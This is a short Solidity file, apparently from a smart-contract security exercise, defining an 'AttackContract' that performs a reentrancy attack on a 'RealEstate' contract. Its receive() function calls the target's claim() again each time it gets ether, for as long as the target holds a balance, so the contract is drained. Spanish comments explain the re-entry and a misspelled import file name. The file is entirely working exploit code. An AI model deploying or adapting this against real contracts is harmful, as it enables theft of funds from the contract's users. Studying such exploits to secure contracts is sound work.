// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./RealState.sol";  // ← RealState sin E

contract AttackContract {
    RealEstate public target;
    uint256 public propertyId;

    constructor(address _target) {
        target = RealEstate(payable(_target));
    }

    // Intenta re-entrar al claim cuando recibe ETH
    receive() external payable {
        if (address(target).balance > 0) {
            target.claim(propertyId);
        }
    }

    function attack(uint256 _propertyId) external {
        propertyId = _propertyId;
        target.claim(_propertyId);
    }
}